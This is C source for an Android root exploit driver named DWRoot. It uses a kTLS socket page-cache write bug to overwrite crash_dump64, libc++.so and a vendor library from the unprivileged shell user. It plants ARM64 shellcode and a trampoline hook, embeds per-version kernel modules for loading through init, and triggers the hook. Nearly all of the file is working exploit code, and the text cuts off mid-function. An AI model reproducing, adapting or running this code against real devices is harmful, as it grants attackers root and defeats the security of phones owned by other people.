// DWRoot: DirtyWrap (CVE-2026-145930) exploit driver for Android.
// Ported from DFRoot (DirtyFrag, CVE-2026-43284): the ESP/AES-CBC page-cache
// write primitive is replaced by the kTLS sk_msg cursor-wrap write.
// Everything else (libc++ hook, init trigger, dfroot.ko, bootstrap) is kept.
//
// DirtyWrap primitive (verified on OPPO PKB110, 6.6.118-android15-8):
//   1. splice target file pages into a kTLS record held open (MSG_MORE)   [slot 0]
//   2. splice 16 TCP-sourced bytes (they occupy the GCM tag's room)       [slot 1]
//   3. send() payload: sk_msg_clone() coalesces instead of adding a slot,
//      the stale cursor wraps to slot 0 -> payload lands on the file pages.
//
// Runs as shell (uid=2000) from /data/local/tmp via adb.
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include "dw_race.h"
#include "dw_log.h"

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#define eos(s) (s + strlen(s))

static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";
static char    *libcxx_ko_target;

struct PatchRestore {
    const char *lib;
    uint64_t    tramp_off;
    uint8_t     tramp_orig[16];
    uint32_t    tramp_pos;
    uint64_t    shell_off;
    uint32_t    shell_len;
    char        shell_orig[2048];
    int         valid;
    int         shell_attempted;
    int         tramp_attempted;
};

static struct PatchRestore g_libcxx_r;
static size_t g_page_size;
static const char *g_stage = "/data/local/tmp/dwroot";
static uint8_t *g_helper_orig;
static size_t g_helper_len;
static int g_helper_attempted;
static uint8_t *g_ko_orig;
static size_t g_ko_len;
static int g_ko_attempted;

/* ---- process identity guard ------------------------------------------- */

/* Kernel-side consumers of our state (the libc++ shellcode, dfroot.ko's UMH
 * chain, the netd listener) all keep init's mount namespace / default
 * fds. If this process is already chrooted or otherwise cannot see the
 * paths we are about to patch, fail before writing anything. */
static int preflight_paths(void) {
    static const char *const required[] = {
        "/system/lib64/libc++.so",
        "/apex/com.android.runtime/bin/crash_dump64",
        "/vendor/bin/insmod",
        "/proc/self/attr/exec",
    };
    for (size_t i = 0; i < sizeof(required)/sizeof(required[0]); i++) {
        if (access(required[i], F_OK) != 0) {
            printf("preflight: missing %s (%s)\n", required[i], strerror(errno));
            return -1;
        }
    }
    return 0;
}

/* ---- DirtyWrap kTLS state --------------------------------------------- */

struct DwTransport {
    int tls;
    int sp[2];
};

/* TLS 1.2 AES-GCM-128 crypto_info with an all-zero key (40 bytes).
 * The key never matters - the record is corrupted on purpose. */
static const uint8_t kCryptoInfo[40] = { 0x03, 0x03, 0x33 };

static void transport_close(struct DwTransport *t) {
    if (t->tls >= 0) close(t->tls);
    if (t->sp[0] >= 0) close(t->sp[0]);
    if (t->sp[1] >= 0) close(t->sp[1]);
    t->tls = t->sp[0] = t->sp[1] = -1;
}

static int transport_open(struct DwTransport *t) {
    struct timeval tv = { .tv_sec = 3, .tv_usec = 0 };
    t->tls = t->sp[0] = t->sp[1] = -1;
    t->tls = socket(AF_INET, SOCK_STREAM, 0);
    if (t->tls < 0) { printf("socket: %s\n", strerror(errno)); return -1; }
    setsockopt(t->tls, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(t->tls, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
        .sin_port   = 0,
    };
    if (bind(t->tls, (struct sockaddr *)&addr, sizeof(addr)) < 0 ||
        getsockname(t->tls, (struct sockaddr *)&addr, &(socklen_t){sizeof(addr)}) < 0 ||
        connect(t->tls, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        printf("loopback setup: %s\n", strerror(errno)); goto fail;
    }
    if (setsockopt(t->tls, SOL_TCP, TCP_ULP, "tls", 4) < 0) {
        printf("setsockopt TCP_ULP tls failed (module missing / denied): %s\n",
               strerror(errno));
        goto fail;
    }
    if (setsockopt(t->tls, SOL_TLS, TLS_TX, kCryptoInfo, sizeof(kCryptoInfo)) < 0) {
        printf("setsockopt TLS_TX: %s\n", strerror(errno)); goto fail;
    }
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, t->sp) < 0) {
        printf("socketpair: %s\n", strerror(errno)); goto fail;
    }
    return 0;
fail:
    transport_close(t);
    return -1;
}

static int ktls_setup(void) {
    struct DwTransport t;
    int ret = transport_open(&t);
    if (ret == 0) transport_close(&t);
    return ret;
}

/* ---- crash_dump64 bridge (for vendor_file targets shell cannot read) --- */

/* vfork + exec crash_dump64 (patched to splicehelper); dup2 write_fd onto fd1
 * (splice mode) or fd0 (read mode, same thing since we pass write_fd as both).
 * mode="r": read LEN bytes to pipe; mode=NULL: splice LEN file-page bytes to pipe.
 */
static int spawn_crash_dump(off_t offset, int len, int write_fd, const char *mode)
{
    char offstr[24], lenstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
    snprintf(lenstr, sizeof(lenstr), "%d", len);
    int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) { printf("vfork failed: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        /* read mode writes to fd 0 (OUT_FD), splice mode to fd 1 (PIPE_FD) */
        if (dup2(write_fd, mode ? 0 : 1) < 0) _exit(1);
        if (mode)
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, mode, lenstr, NULL);
        else
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, "", lenstr, NULL);
        _exit(1);
    }
    int st = 0;
    pid_t waited;
    do {
        waited = waitpid(pid, &st, 0);
    } while (waited < 0 && errno == EINTR);
    if (waited != pid) return -1;
    return st;
}

/* Read len bytes from vendor file at offset via the crash_dump bridge. */
static int read_vendor_content(off_t offset, uint8_t *buf, int len) {
    int rdpipe[2];
    if (pipe(rdpipe) < 0) { printf("pipe failed: %s\n", strerror(errno)); return -1; }
    int status = spawn_crash_dump(offset, len, rdpipe[1], "r");
    close(rdpipe[1]);
    int n = 0;
    if (status >= 0 && WIFEXITED(status) && WEXITSTATUS(status) == 0) {
        while (n < len) {
            ssize_t r = read(rdpipe[0], buf + n, (size_t)(len - n));
            if (r < 0) {
                if (errno == EINTR) continue;
                break;
            }
            if (r == 0) break;
            n += (int)r;
        }
    }
    close(rdpipe[0]);
    if (n != len) {
        if (status >= 0 && WIFEXITED(status)) {
            static const char *const meanings[] = {
                "success",
                "open failed or read returned fewer bytes than requested",
                "write to pipe returned fewer bytes than requested",
                "OUT_FD is not a pipe (fd sanitized by SELinux transition?)",
            };
            int ec = WEXITSTATUS(status);
            printf("read_vendor at 0x%lx got %d/%d bytes: exit %d (%s)\n",
                   (long)offset, n, len, ec,
                   ec < 4 ? meanings[ec] : "unknown");
        } else if (status >= 0 && WIFSIGNALED(status)) {
            printf("read_vendor at 0x%lx got %d/%d bytes: signal %d\n",
                   (long)offset, n, len, WTERMSIG(status));
        } else {
            printf("read_vendor at 0x%lx got %d/%d bytes (status 0x%x)\n",
                   (long)offset, n, len, status);
        }
        return -1;
    }
    return 0;
}

static void drop_page_cache(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd >= 0) {
        (void)posix_fadvise(fd, 0, 0, POSIX_FADV_DONTNEED);
        close(fd);
    }
}

static int stage_blob_write(const char *name, const void *data, size_t len) {
    char path[192];
    snprintf(path, sizeof(path), "%s/%s", g_stage, name);
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_NOFOLLOW | O_CLOEXEC, 0600);
    if (fd < 0) return -1;
    size_t done = 0;
    while (done < len) {
        ssize_t n = write(fd, (const char *)data + done, len - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { close(fd); return -1; }
        done += (size_t)n;
    }
    if (fsync(fd) != 0) { close(fd); return -1; }
    return close(fd);
}

static int stage_blob_read(const char *name, void *data, size_t len) {
    char path[192];
    snprintf(path, sizeof(path), "%s/%s", g_stage, name);
    int fd = open(path, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) return errno == ENOENT ? -1 : -2;
    size_t done = 0;
    while (done < len) {
        ssize_t n = read(fd, (char *)data + done, len - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { close(fd); return -2; }
        done += (size_t)n;
    }
    close(fd);
    return 0;
}

static void stage_blob_remove(const char *name) {
    char path[192];
    snprintf(path, sizeof(path), "%s/%s", g_stage, name);
    unlink(path);
}

/* ---- DirtyWrap write --------------------------------------------------- */

/* Write len payload bytes into path's page cache starting at foff.
 * use_helper=0: splice file pages directly (file readable by shell).
 * use_helper=1: splice via crash_dump64 bridge (vendor_file).
 * Returns 0 on success (verified), -1 on error.
 */
static int dw_race_crash_dump_fill(void *ctx, off_t off, size_t n, int pipe_w) {
    (void)ctx;
    int st = spawn_crash_dump(off, (int)n, pipe_w, NULL);
    return (st >= 0 && WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

#define DW_RACE_CHUNK_MAX 15
#define DW_RACE_ATTEMPTS 500

static int patch_file_dw(const char *path, const char *payload, size_t len,
                         size_t foff, int use_helper) {
    int file_fd = -1;
    uint8_t *check = NULL;
    int result = -1;
    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s: %s\n", path, strerror(errno));
            return -1;
        }
    }
    check = malloc(g_page_size);
    if (!check) goto done;
    size_t pos = 0;
    while (pos < len) {
        /* never straddle a page boundary */
        size_t n = len - pos;
        size_t pageleft = g_page_size - ((foff + pos) & (g_page_size - 1));
        if (n > pageleft) n = pageleft;
        int wrote = 0;
        struct DwTransport t;
        int pfd[2] = {-1, -1};
        if (transport_open(&t) == 0) {
            if (pipe(pfd) == 0) {
                int ok = 0;
                if (use_helper) {
                    int st = spawn_crash_dump((off_t)(foff + pos), (int)n, pfd[1], NULL);
                    ok = (st >= 0 && WIFEXITED(st) && WEXITSTATUS(st) == 0);
                } else {
                    off_t off = (off_t)(foff + pos);
                    ok = (splice(file_fd, &off, pfd[1], NULL, n, SPLICE_F_MOVE) == (ssize_t)n);
                }
                if (ok)
                    ok = (splice(pfd[0], NULL, t.tls, NULL, n, SPLICE_F_MORE) == (ssize_t)n);
                if (ok)
                    ok = (send(t.sp[0], "CCCCCCCCCCCCCCCC", 16, 0) == 16);
                if (ok)
                    ok = (splice(t.sp[1], NULL, pfd[1], NULL, 16, 0) == 16);
                if (ok)
                    ok = (splice(pfd[0], NULL, t.tls, NULL, 16, SPLICE_F_MORE) == 16);
                if (ok)
                    ok = (send(t.tls, payload + pos, n, MSG_MORE) == (ssize_t)n);
                (void)send(t.tls, "Z", 1, 0);
                uint8_t drain[4096];
                (void)recv(t.tls, drain, sizeof(drain), MSG_DONTWAIT);
                if (ok) {
                    int vr = use_helper
                        ? read_vendor_content((off_t)(foff + pos), check, (int)n)
                        : (pread(file_fd, check, n, (off_t)(foff + pos)) == (ssize_t)n ? 0 : -1);
                    if (vr == 0 && memcmp(check, payload + pos, n) == 0) {
                        pos += n;
                        wrote = 1;
                    }
                }
                close(pfd[0]);
                close(pfd[1]);
            }
            transport_close(&t);
        }
        if (wrote) continue;

        /* Pre-6.5 kernels lack splice_to_socket(): race a helper send against
         * the multi-segment splice, in records of at most 15 payload bytes. */
        size_t seg_end = pos + n;
        while (pos < seg_end) {
            size_t r = seg_end - pos;
            if (r > DW_RACE_CHUNK_MAX) r = DW_RACE_CHUNK_MAX;
            int chunk_ok = 0;
            struct DwTransport rt;
            int rpfd[2] = {-1, -1};
            int have_transport = 0;
            struct dw_race_session race_session;
            int have_session = 0;
            for (int attempt = 1; attempt <= DW_RACE_ATTEMPTS && !chunk_ok; attempt++) {
                if (!have_transport) {
                    if (transport_open(&rt) != 0) continue;
                    if (pipe(rpfd) < 0) {
                        transport_close(&rt);
                        continue;
                    }
                    have_transport = 1;
                }
                if (!have_session) {
                    if (dw_race_session_start(&race_session, rt.tls) != 0) {
                        close(rpfd[0]);
                        close(rpfd[1]);
                        rpfd[0] = rpfd[1] = -1;
                        transport_close(&rt);
                        have_transport = 0;
                        continue;
                    }
                    have_session = 1;
                }
                int rc = dw_race_session_attempt(
                    &race_session, rt.sp[0], rt.sp[1], rpfd[0], rpfd[1],
                    (off_t)(foff + pos), (const unsigned char *)payload + pos,
                    r, use_helper ? dw_race_crash_dump_fill : dw_race_splice_file_fill,
                    use_helper ? NULL : &file_fd, DW_RACE_DEFAULT_DELAY);
                if (rc != 0) {
                    have_session = 0;
                    close(rpfd[0]);
                    close(rpfd[1]);
                    rpfd[0] = rpfd[1] = -1;
                    transport_close(&rt);
                    have_transport = 0;
                    continue;
                }
                int vr = use_helper
                    ? read_vendor_content((off_t)(foff + pos), check, (int)r)
                    : (pread(file_fd, check, r, (off_t)(foff + pos)) == (ssize_t)r ? 0 : -1);
                if (vr == 0 && memcmp(check, payload + pos, r) == 0) {
                    pos += r;
                    chunk_ok = 1;
                }
            }
            if (have_session) dw_race_session_stop(&race_session);
            if (have_transport) {
                close(rpfd[0]);
                close(rpfd[1]);
                transport_close(&rt);
            }
            if (!chunk_ok) {
                printf("patch_file_dw: race failed at 0x%zx after %d attempts\n",
                       foff + pos, DW_RACE_ATTEMPTS);
                goto done;
            }
        }
    }
    printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    result = 0;
done:
    free(check);
    if (!use_helper) close(file_fd);
    return result;
}

/* ---- KO and splicehelper blobs ---- */

extern char libcxx_start[];
extern char libcxx_data[];
extern uint32_t libcxx_len;
extern char libcxx_first_inst_copy[];
extern uint32_t libcxx_ko_target_off;
extern uint32_t libcxx_mutex_off;
extern uint32_t libcxx_fail_off;

static char g_run_tag[24];   /* unique per-run marker suffix, e.g. "31415" */

asm(
    ".section .rodata\n"
    ".global dfroot_ko_12_5_10_start\n.global dfroot_ko_12_5_10_end\n"
    "dfroot_ko_12_5_10_start:\n.incbin \"ko/dfroot-android12-5.10.ko\"\ndfroot_ko_12_5_10_end:\n"
    ".global dfroot_ko_13_5_10_start\n.global dfroot_ko_13_5_10_end\n"
    "dfroot_ko_13_5_10_start:\n.incbin \"ko/dfroot-android13-5.10.ko\"\ndfroot_ko_13_5_10_end:\n"
    ".global dfroot_ko_13_5_15_start\n.global dfroot_ko_13_5_15_end\n"
    "dfroot_ko_13_5_15_start:\n.incbin \"ko/dfroot-android13-5.15.ko\"\ndfroot_ko_13_5_15_end:\n"
    ".global dfroot_ko_13_6_1_start\n.global dfroot_ko_13_6_1_end\n"
    "dfroot_ko_13_6_1_start:\n.incbin \"ko/dfroot-android13-6.1.ko\"\ndfroot_ko_13_6_1_end:\n"
    ".global dfroot_ko_14_5_15_start\n.global dfroot_ko_14_5_15_end\n"
    "dfroot_ko_14_5_15_start:\n.incbin \"ko/dfroot-android14-5.15.ko\"\ndfroot_ko_14_5_15_end:\n"
    ".global dfroot_ko_14_6_1_start\n.global dfroot_ko_14_6_1_end\n"
    "dfroot_ko_14_6_1_start:\n.incbin \"ko/dfroot-android14-6.1.ko\"\ndfroot_ko_14_6_1_end:\n"
    ".global dfroot_ko_15_6_6_start\n.global dfroot_ko_15_6_6_end\n"
    "dfroot_ko_15_6_6_start:\n.incbin \"ko/dfroot-android15-6.6.ko\"\ndfroot_ko_15_6_6_end:\n"
    ".global dfroot_ko_16_6_12_start\n.global dfroot_ko_16_6_12_end\n"
    "dfroot_ko_16_6_12_start:\n.incbin \"ko/dfroot-android16-6.12.ko\"\ndfroot_ko_16_6_12_end:\n"
    ".global dfroot_ko_17_6_18_start\n.global dfroot_ko_17_6_18_end\n"
    "dfroot_ko_17_6_18_start:\n.incbin \"ko/dfroot-android17-6.18.ko\"\ndfroot_ko_17_6_18_end:\n"
);

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper\"\nsplice_helper_end:\n"
);

extern char dfroot_ko_12_5_10_start[], dfroot_ko_12_5_10_end[];
extern char dfroot_ko_13_5_10_start[], dfroot_ko_13_5_10_end[];
extern char dfroot_ko_13_5_15_start[], dfroot_ko_13_5_15_end[];
extern char dfroot_ko_13_6_1_start[],  dfroot_ko_13_6_1_end[];
extern char dfroot_ko_14_5_15_start[], dfroot_ko_14_5_15_end[];
extern char dfroot_ko_14_6_1_start[],  dfroot_ko_14_6_1_end[];
extern char dfroot_ko_15_6_6_start[],  dfroot_ko_15_6_6_end[];
extern char dfroot_ko_16_6_12_start[], dfroot_ko_16_6_12_end[];
extern char dfroot_ko_17_6_18_start[], dfroot_ko_17_6_18_end[];
extern char splice_helper_start[], splice_helper_end[];

struct KoImage { int android_release, kver_major, kver_minor; const char *start, *end; };

static const struct KoImage *select_ko_image(int andr, int major, int minor) {
    static const struct KoImage imgs[] = {
        {12, 5, 10, dfroot_ko_12_5_10_start, dfroot_ko_12_5_10_end},
        {13, 5, 10, dfroot_ko_13_5_10_start, dfroot_ko_13_5_10_end},
        {13, 5, 15, dfroot_ko_13_5_15_start, dfroot_ko_13_5_15_end},
        {13, 6,  1, dfroot_ko_13_6_1_start,  dfroot_ko_13_6_1_end},
        {14, 5, 15, dfroot_ko_14_5_15_start, dfroot_ko_14_5_15_end},
        {14, 6,  1, dfroot_ko_14_6_1_start,  dfroot_ko_14_6_1_end},
        {15, 6,  6, dfroot_ko_15_6_6_start,  dfroot_ko_15_6_6_end},
        {16, 6, 12, dfroot_ko_16_6_12_start, dfroot_ko_16_6_12_end},
        {17, 6, 18, dfroot_ko_17_6_18_start, dfroot_ko_17_6_18_end},
    };
    for (size_t i = 0; i < sizeof(imgs)/sizeof(imgs[0]); i++) {
        if (imgs[i].kver_major == major && imgs[i].kver_minor == minor &&
            imgs[i].android_release == andr)
            return &imgs[i];
    }
    return NULL;
}

static int read_device_versions(int *andr, int *major, int *minor) {
    struct utsname u;
    if (uname(&u) != 0) return -1;
    if (sscanf(u.release, "%d.%d", major, minor) != 2) return -1;
    const char *m = strstr(u.release, "android");
    if (!m) {
        printf("uname -r is missing Android version, trying getprop\n");
        char vendor_ver[5] = {0};
        char release[15];
        FILE *f = popen("getprop ro.vendor.build.version.release", "r");
        if (!f) return -1;
        if (!fgets(vendor_ver, sizeof(vendor_ver), f)) { pclose(f); return -1; }
        pclose(f);
        if (!vendor_ver[0]) return -1;
        sprintf(release, "android");
        sprintf(eos(release), "%s", vendor_ver);
        m = release;
    }
    *andr = atoi(m + 7);
    return (*andr > 0) ? 0 : -1;
}

/* Write splicehelper into crash_dump64 page cache. Doubles as the
 * vulnerability check: if verification fails the device is not vulnerable. */
static int patch_helper(void) {
    size_t len = (size_t)(splice_helper_end - splice_helper_start);
    g_helper_orig = malloc(len);
    if (!g_helper_orig) return -1;
    int ofd = open(kCrashDump, O_RDONLY);
    int recovery_state = stage_blob_read("crash_dump.orig", g_helper_orig, len);
    if (recovery_state == -1) {
        if (ofd < 0 || pread(ofd, g_helper_orig, len, 0) != (ssize_t)len ||
            stage_blob_write("crash_dump.orig", g_helper_orig, len) != 0) {
            if (ofd >= 0) close(ofd);
            printf("patch: cannot save crash_dump64 original bytes\n");
            return -1;
        }
    } else if (recovery_state != 0) {
        if (ofd >= 0) close(ofd);
        printf("patch: crash_dump recovery blob is truncated or unreadable\n");
        return -1;
    }
    close(ofd);
    g_helper_len = len;
    g_helper_attempted = 1;
    printf("patch: crash_dump64 <- splicehelper (%zu bytes)\n", len);
    int ret = patch_file_dw(kCrashDump, splice_helper_start, len, 0, 0);
    if (ret) { printf("patch: crash_dump64 patch failed: %d\n", ret); return ret; }

    return 0;
}

static int patch_ko(void) {
    int andr = 0, major = 0, minor = 0;
    if (read_device_versions(&andr, &major, &minor) != 0) {
        printf("Can't parse kernel version - Non-GKI device? (unsupported)\n"); return 1;
    }
    const struct KoImage *ko = select_ko_image(andr, major, minor);
    if (!ko || ko->start == ko->end) {
        printf("Unsupported kernel %d.%d android %d\n", major, minor, andr); return 1;
    }
    printf("Using KMI: android%d-%d.%d\n",
             ko->android_release, ko->kver_major, ko->kver_minor);

    size_t len = (size_t)(ko->end - ko->start);
    char recorded_target[64] = {0};
    int target_state = stage_blob_read("vendor.target", recorded_target,
                                       sizeof(recorded_target));
    if (target_state == 0) {
        if (!memchr(recorded_target, '\0', sizeof(recorded_target)) ||
            strcmp(recorded_target, libcxx_ko_target) != 0) {
            printf("patch: recovery snapshot belongs to a different vendor carrier\n");
            return -1;
        }
    } else if (target_state == -1) {
        char recovery_path[192];
        snprintf(recovery_path, sizeof(recovery_path), "%s/vendor.orig", g_stage);
        if (access(recovery_path, F_OK) == 0) {
            printf("patch: vendor original exists without a valid target identity\n");
            return -1;
        }
        if (stage_blob_write("vendor.target", libcxx_ko_target,
                             sizeof(recorded_target)) != 0) return -1;
    } else {
        printf("patch: vendor target recovery record is invalid\n");
        return -1;
    }
    g_ko_orig = malloc(len);
    if (!g_ko_orig) return -1;
    int vendor_state = stage_blob_read("vendor.orig", g_ko_orig, len);
    if (vendor_state == -1) {
        for (size_t pos = 0; pos < len;) {
            size_t chunk = len - pos;
            if (chunk > 4096) chunk = 4096;
            if (read_vendor_content((off_t)pos, g_ko_orig + pos, (int)chunk) != 0) {
                printf("patch: cannot save vendor carrier original bytes\n");
                return -1;
            }
            pos += chunk;
        }
    } else if (vendor_state != 0) {
        printf("patch: vendor recovery blob is truncated or unreadable\n");
        return -1;
    }
    if (stage_blob_write("vendor.orig", g_ko_orig, len) != 0) return -1;
    g_ko_len = len;
    g_ko_attempted = 1;
    printf("patch: %s <- dfroot.ko (%zu bytes)\n", libcxx_ko_target, len);
    int ret = patch_file_dw(libcxx_ko_target, ko->start, len, 0, 1);
    if (ret) printf("patch: %s patch failed: %d\n", libcxx_ko_target, ret);
    return ret;
}

static int cleanup(void) {
    int failed = 0;
    int trampoline_safe = !g_libcxx_r.tramp_attempted;
    int vendor_safe = !g_ko_attempted;
    if (g_libcxx_r.valid) {
        printf("\n=== cleanup ===\n");
        if (g_libcxx_r.tramp_attempted) {
            printf("restoring trampoline in %s\n", g_libcxx_r.lib);
            if (patch_file_dw(g_libcxx_r.lib, (char *)g_libcxx_r.tramp_orig, 16,
                              (size_t)g_libcxx_r.tramp_off, 0) == 0) {
                trampoline_safe = 1;
                stage_blob_remove("hook_tramp.orig");
            } else failed = 1;
        }
        /* Never remove the branch target while a live branch may still point
         * at it. If trampoline restoration failed, retain the shellcode. */
        if (g_libcxx_r.shell_attempted && trampoline_safe) {
            printf("restoring shellcode in %s\n", g_libcxx_r.lib);
            if (patch_file_dw(g_libcxx_r.lib, g_libcxx_r.shell_orig, g_libcxx_r.shell_len,
                              (size_t)g_libcxx_r.shell_off, 0) == 0)
                stage_blob_remove("hook_shell.orig");
            else failed = 1;
        }
    }
    /* The vendor carrier still needs the patched crash_dump bridge. Restore it
     * before restoring crash_dump64 itself. */
    if (g_ko_attempted && g_ko_orig && libcxx_ko_target) {
        printf("restoring vendor carrier in %s\n", libcxx_ko_target);
        if (patch_file_dw(libcxx_ko_target, (char *)g_ko_orig, g_ko_len, 0, 1) == 0) {
            vendor_safe = 1;
            stage_blob_remove("vendor.orig");
            stage_blob_remove("vendor.target");
        } else failed = 1;
    }
    if (g_helper_attempted && g_helper_orig && vendor_safe) {
        printf("restoring %s\n", kCrashDump);
        if (patch_file_dw(kCrashDump, (char *)g_helper_orig, g_helper_len, 0, 0) == 0)
            stage_blob_remove("crash_dump.orig");
        else failed = 1;
    }
    if (vendor_safe) {
        drop_page_cache(kCrashDump);
    }
    if (vendor_safe && libcxx_ko_target)
        drop_page_cache(libcxx_ko_target);
    free(g_helper_orig);
    free(g_ko_orig);
    g_helper_orig = NULL;
    g_ko_orig = NULL;
    if (failed)
        printf("cleanup: ERROR - recovery originals retained under %s; reboot or retry recovery\n",
               g_stage);
    return failed ? -1 : 0;
}

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);

static int patch_hook(const char *lib, const char *sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, struct PatchRestore *restore) {
    const uint32_t BRANCH = 0x14000000;
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);
    if (stage_len < 4 || first_inst_copy < stage_data ||
        first_inst_copy + 4 > stage_data + stage_len ||
        start_delta > stage_len - 4) {
        printf("invalid shellcode layout\n");
        return -1;
    }

    size_t padded = ((size_t)stage_len + 15u) & ~(size_t)15u;
    if (padded > sizeof(restore->shell_orig)) {
        printf("shellcode too large to save (%u)\n", stage_len);
        return -1;
    }

    uint64_t hook_off, shell_off; uint32_t first_insn;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, padded)) {
        printf("failed to find offsets for %s\n", lib); return 1;
    }
    if (shell_off + padded < shell_off || hook_off + 16 < hook_off) {
        printf("invalid offsets for %s\n", lib); return -1;
    }
    if (shell_off + padded > (uint64_t)INT64_MAX) {
        printf("shellcode offset out of range for %s\n", lib); return -1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%zu\n", hook_off, shell_off, padded);

    int64_t branch_delta = (int64_t)(shell_off + start_delta) - (int64_t)hook_off;
    int64_t return_delta = (int64_t)(hook_off + 4) -
                           (int64_t)(shell_off + stage_len - 4);
    if ((hook_off & 3) || (shell_off & 3) || (branch_delta & 3) ||
        (return_delta & 3) || branch_delta < -(1LL << 27) ||
        branch_delta >= (1LL << 27) || return_delta < -(1LL << 27) ||
        return_delta >= (1LL << 27)) {
        printf("shellcode branch target is misaligned or outside +/-128MiB\n");
        return -1;
    }
    uint32_t hook_insn = BRANCH | (((uint32_t)(branch_delta >> 2)) & 0x03ffffff);

    if (first_insn == hook_insn) {
        /* We cannot prove this is our payload (a stale patch from another
         * build or run could have the same branch), so treat it as refuse. */
        printf("%s already has a branch at the hook site; refusing to stack a second hook\n", lib);
        return -1;
    }
    uint32_t jmpback = BRANCH | (((uint32_t)(return_delta >> 2)) & 0x03ffffff);
    char *buf = calloc(1, padded);
    if (!buf) return -1;
    memcpy(buf, stage_data, stage_len);
    *(uint32_t *)&buf[stage_len - 4] = jmpback;
    *(uint32_t *)&buf[first_inst_copy - stage_data] = first_insn;

    /* Save/restore aligned 16-byte blocks, like LSPrivilege's 43284 backend.
     * The saved block is what we actually overwrite on this run; if the page
     * was already modified by an earlier run, restoring it is only a
     * best-effort cleanup and reboot remains the authoritative reset. */
    uint64_t tramp_aligned = hook_off & ~(uint64_t)15;
    uint32_t tramp_pos = (uint32_t)(hook_off & 15u);
    uint8_t tramp_blk[16];
    int ok = 1;
    /* Do not install a hook we cannot uninstall. */
    if (tramp_pos + 4 > 16) { free(buf); return -1; }
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); free(buf); return -1; }
    /* Restore must be able to put back exactly the bytes it changes. The
     * first 4-byte branch is patched only after the whole 16-byte block was
     * saved; shellcode is padded to 16-byte blocks, matching LSPrivilege. */
    ssize_t sn = pread(fd, restore->shell_orig, padded, (off_t)shell_off);
    ssize_t tn = pread(fd, tramp_blk, 16, (off_t)tramp_aligned);
    if (sn != (ssize_t)padded || tn != 16) {
        printf("pread save failed for %s: shell=%zd/%zu tramp=%zd/16\n", lib, sn, padded, tn);
        ok = 0;
    }
    close(fd);
    if (!ok) { free(buf); return -1; }
    int shell_recovery = stage_blob_read("hook_shell.orig", restore->shell_orig, padded);
    int tramp_recovery = stage_blob_read("hook_tramp.orig", tramp_blk, 16);
    if (shell_recovery != tramp_recovery || shell_recovery == -2) {
        printf("patch: hook recovery blobs are incomplete or unreadable\n");
        free(buf); return -1;
    }
    if ((shell_recovery == -1 &&
         stage_blob_write("hook_shell.orig", restore->shell_orig, padded) != 0) ||
        (tramp_recovery == -1 &&
         stage_blob_write("hook_tramp.orig", tramp_blk, 16) != 0)) {
        free(buf); return -1;
    }
    memcpy(restore->tramp_orig, tramp_blk, 16);
    memcpy(&tramp_blk[tramp_pos], &hook_insn, 4);

    restore->lib           = lib;
    restore->shell_off     = shell_off;
    restore->shell_len     = (uint32_t)padded;
    restore->tramp_off     = tramp_aligned;
    restore->tramp_pos     = tramp_pos;
    restore->valid         = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", lib, padded);
    restore->shell_attempted = 1;
    int ret = patch_file_dw(lib, buf, padded, shell_off, 0);
    free(buf);
    if (ret) { printf("patch: %s shellcode patch failed: %d\n", lib, ret); return ret; }

    printf("patch: %s <- trampoline (16 bytes @ %#llx, word +%u)\n",
           lib, (unsigned long long)tramp_aligned, tramp_pos);
    restore->tramp_attempted = 1;
    int ret2 = patch_file_dw(lib, (char *)tramp_blk, 16, (size_t)tramp_aligned, 0);
    if (ret2) printf("patch: %s trampoline patch failed: %d\n", lib, ret2);
    return ret2;
}

static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static const char *detect_ko_target(void) {
    static const char *const candidates[] = {
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
